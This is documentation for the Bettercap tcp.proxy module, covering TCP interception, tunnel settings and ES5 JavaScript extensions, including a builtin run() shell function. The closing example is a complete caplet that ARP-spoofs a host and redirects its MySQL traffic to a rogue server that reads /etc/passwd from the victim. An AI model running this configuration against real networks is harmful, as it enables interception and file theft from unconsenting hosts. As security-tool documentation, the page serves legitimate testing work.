---
title: TCP proxy and JavaScript extensions (tcp.proxy)
description: Compare the Bettercap TCP proxy with application-level HTTP and HTTPS proxies and review support for JavaScript extensions.
sidebar:
  label: tcp.proxy
---

Bettercap’s **tcp.proxy** module processes TCP byte streams and supports JavaScript extensions.

A [spoofer](/modules/ethernet/spoofers/introduction/) can send matching TCP traffic to this proxy. The proxy then handles port redirections as needed.

The optional `tcp.tunnel` parameter can be used to redirect traffic. It sends traffic from `tcp.address` to `tcp.tunnel.address`.

TCP represents a stream of bytes. Message boundaries depend on the application protocol.

See [HTTP message handling](/modules/ethernet/proxies/httpproxy/) and [JavaScript extensions](/usage/scripting/).

## How the proxy works

The TCP proxy listens on a local address and port number. It accepts incoming TCP connections from clients that reach that listener.

The spoofer can redirect selected network traffic to that local listener. The proxy then opens a separate connection to the target address and port.

Raw byte streams then flow between the client and the target service. The proxy process stays in the middle of the byte stream.

The remote target side is set by the tcp.address and tcp.port settings. The target address is required before the proxy module can start.

The target port defaults to 443, the usual HTTPS service port. The local listener uses the configured proxy address and proxy port settings.

The proxy listen address defaults to the active interface address. The proxy listen port defaults to local port 8443.

The TCP proxy does not understand message formats by itself. It only sees an unstructured stream of raw bytes.

The protocol can place message boundaries anywhere in that stream. Without a protocol parser, the proxy cannot tell where one message ends.

That is why message handling belongs in a script or a higher level proxy. Use the HTTP proxy pages when the task involves HTTP message handling.

Use the scripting guide when the task needs custom logic. Use tcp.proxy when access to a raw TCP stream is enough.

The examples below show how to combine the proxy with other modules.

## Tunnels and redirection

The optional tunnel settings change where the proxy actually connects. The tunnel address and tunnel port settings are both optional values.

When set, traffic from the configured target goes to the tunnel endpoint. This lets a local service stand in for a remote service instead.

The tunnel configuration does not replace the required target address. The target address still defines the traffic selected by the spoofer.

The tunnel endpoint is the local service that receives the redirected flow. A local server process can listen on that configured endpoint.

The rogue MySQL example later on uses exactly this pattern. It sends MySQL traffic to a local server listening on port 3306.

Keep the target and tunnel roles clear during setup. The target address is what clients believe they are actually reaching.

The tunnel endpoint is what the proxy actually reaches on their behalf. A wrong target and tunnel pair sends traffic to the wrong service.

## Writing extensions

A proxy script is a script file loaded directly by the module. The script path comes from the proxy script setting.

Each proxy extension must define at least one required function. The optional onLoad function runs as soon as the script is loaded.

The onData function runs whenever new traffic data is available.

The onData function receives the source, destination and current data buffer. The data argument is a byte array.

The function should return a modified byte array or integer array. Returning a changed buffer tells the proxy to replace the original payload bytes.

Returning the same buffer leaves the forwarded flow completely unchanged. The embedded script runtime is limited strictly to ES5 syntax.

Avoid newer language syntax such as for of loops or class declarations. Use plain arrays and simple functions in the example script style.

The sample code shows how to log bytes as numbers or readable text. It also shows how to change one single byte in the data buffer.

The sample also shows the newer return form for version 2.41.2 and later. Scripts can read local files, write files and execute shell commands.

They can also read and set bettercap environment variables. Several builtin logging helpers write directly to the session console.

Use these logging helpers to report what your script observes. The builtin function table earlier lists every available helper function.

## Practical notes

Start with a small controlled test against a known TCP port. Use a spoofer configuration that targets only one local host.

Confirm the proxy listener is reachable before you enable any traffic redirection. Then enable the TCP proxy and watch the session output log.

Add detailed script logging when bytes move but behavior looks wrong. A script can alter every single byte that passes through the proxy.

Keep its data changes narrow and easy to review later. Log the source and destination addresses while you debug the flow.

Check both directions of the TCP stream during analysis. A rule that only handles client bytes may miss all server responses.

The proxy needs an available local port before it can bind. Change the proxy port setting when another service owns the default.

Check the host firewall rules when redirected traffic does not arrive. The spoofer must also select the same target address and port.

Stop the TCP proxy module when the test session ends. Stop the associated spoofer module as well.

Leaving either module running changes how traffic flows on the network. Clear custom script paths before you start another test session.

## Common failure modes

A missing target address stops the proxy module from starting correctly. Set the required tcp.address value before you enable the module.

A wrong target port value selects the wrong network traffic. Confirm that the target port matches the service under test exactly.

A tunnel address can point to a closed local service. Check that the local tunnel server process is running.

Confirm the tunnel address and tunnel port values are correct. Without tunnel settings traffic goes to the original target address instead.

A runtime script error can stop data handling for that connection. Check the session logs for script runtime errors.

Confirm that onData returns the expected array data type. Test the script with a tiny sample payload first.

Remember that the embedded runtime only supports ES5 syntax. Message framing errors often look like broken applications to users.

The proxy forwards raw bytes and does not repair message boundaries. The app or custom script must parse its own protocol correctly.

Use an HTTP proxy module when HTTP message awareness is required.

## How Tos

- [How to Intercept SSH and TCP Traffic](/how-to/network/intercept-ssh-tcp/)
- [How to Steal Files with a Rogue MySQL Server](/how-to/network/rogue-mysql-file-theft/)

## Commands

### `tcp.proxy on`

Start the TCP proxy.

### `tcp.proxy off`

Stop the TCP proxy.

## Parameters

| Parameter            | Default               | Description                                       |
| -------------------- | --------------------- | ------------------------------------------------- |
| `tcp.address`        |                       | **Mandatory** remote address of the TCP proxy.    |
| `tcp.port`           | `443`                 | TCP port to redirect when the proxy is activated. |
| `tcp.proxy.address`  | `<interface address>` | Address to bind the TCP proxy to.                 |
| `tcp.proxy.port`     | `8443`                | Port to bind the TCP proxy to.                    |
| `tcp.proxy.script`   |                       | Path of a proxy module script.                    |
| `tcp.tunnel.address` |                       | Address to redirect the TCP tunnel to (optional). |
| `tcp.tunnel.port`    |                       | Port to redirect the TCP tunnel to (optional)     |

## Modules

Each JavaScript extension must declare at least one of the functions below.

```js
// called when the script is loaded
function onLoad() {
  // ...
}

// called when data is available
// from: String, to: String, data: ByteArray
// return: ByteArray|int[]
function onData(from, to, data) {
  log(data) // 104 101 108 108 111
  log(String.fromCharCode.apply(null, data)) // "hello"
  // modify 1 byte of data
  data[0] = "a".charCodeAt()
  return data

  // return new array of int, only on bettercap >= 2.41.2
  new_payload = "world"
  function charToInt(value) { return value.charCodeAt() }
  new_data = new_payload.split("").map(charToInt) // [119,111,114,108,100]
  return new_data
}
```

Modules can change the `data` buffer and return it, signaling the proxy to override the original buffer.

## Builtin Functions

The JS interpreter is [limited to ES5](https://github.com/robertkrimen/otto?tab=readme-ov-file#caveat-emptor) (no for/of, typed arrays, classes... )

Modules can use the following builtin functions.

| Function                                    | Description                                                                   |
| ------------------------------------------- | ----------------------------------------------------------------------------- |
| `readDir("/path/")`                         | Return the contents of a directory as a string array.                         |
| `readFile("/path/to/file")`                 | Return the contents of a file as a string.                                    |
| `writeFile("/path/to/file", "hello world")` | Write the string `hello world` to a file, returns `null` or an error message. |
| `log_debug("message")`                      | Log a message in the interactive session (its level will be `DEBUG`).         |
| `log_info("message")`                       | Log a message in the interactive session (its level will be `INFO`).          |
| `log_warn("message")`                       | Log a message in the interactive session (its level will be `WARNING`).       |
| `log_error("message")`                      | Log a message in the interactive session (its level will be `ERROR`).         |
| `log_fatal("message")`                      | Log a message in the interactive session (its level will be `FATAL`).         |
| `log("message")`                            | Shortcut for `log_info("message")`.                                           |
| `btoa("message")`                           | Encode a message to base64.                                                   |
| `atob("bWVzc2FnZQ==")`                      | Decode a message from base64.                                                 |
| `gzipCompress("plaintext data")`            | Compress a string using gzip encoding.                                        |
| `gzipDecompress(")9�\+�I��+I�(QHI,I����")`  | Decompress a gzip encoded string.                                             |
| `env("iface.ipv4")`                         | Read a variable.                                                              |
| `env("foo", "bar")`                         | Set a variable.                                                               |
| `run("command")`                            | Execute a shell command and return the output as a string.                    |
| `fileExists("/path/to/file")`               | Return `true` if the file exists, otherwise `false`.                          |
| `loadJSON("/path/to/file.json")`            | Load and parse a JSON file, returns a JS object.                              |
| `saveJSON("/path/to/file.json", object)`    | Serialize and save a JS object as JSON to the specified file.                 |
| `saveToFile("/path.txt", "data")`           | Save raw string data to a file.                                               |
| `onEvent("event.tag", callback)`            | Register a JS callback for the given session event tag.                       |
| `removeEventListener("event.tag")`          | Remove a previously registered event listener for the given tag.              |
| `addSessionEvent("tag", data)`              | Trigger a session event from within the script with a custom tag and payload. |

## Examples

The [rogue-mysql-server.cap](https://github.com/bettercap/caplets/blob/master/rogue-mysql-server.cap) spoofs a single host.
It redirects MySQL traffic to a [rogue server](/modules/ethernet/servers/mysqlserver/):

```bash
# set the target for arp spoofing
set arp.spoof.targets 192.168.1.236

# bind rogue mysql server to localhost and
# set the file we want to read
set mysql.server.address 127.0.0.1
set mysql.server.port 3306
set mysql.server.infile /etc/passwd
mysql.server on

# set the ip from the mysql server we want to impersonate
set tcp.address 93.184.216.34
set tcp.port 3306

# set the ip from the rogue mysql server
set tcp.tunnel.address 127.0.0.1
set tcp.tunnel.port 3306

# go ^_^
tcp.proxy on
arp.spoof on
```
